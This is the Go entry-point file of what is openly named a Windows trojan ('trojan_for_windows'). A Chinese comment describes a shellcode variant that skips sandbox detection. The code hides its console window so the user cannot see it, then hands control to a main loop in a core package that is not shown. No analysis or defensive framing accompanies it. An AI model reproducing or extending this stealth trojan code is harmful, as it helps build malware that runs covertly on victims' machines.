package main

import (
	"github.com/lxn/win"

	"trojan_for_windows/core"
)

// 主程序逻辑：shellcode 变体不做防沙箱检测，隐藏窗口后进入统一主循环。
func main() {
	win.ShowWindow(win.GetConsoleWindow(), win.SW_HIDE)
	core.MainLoop()
}
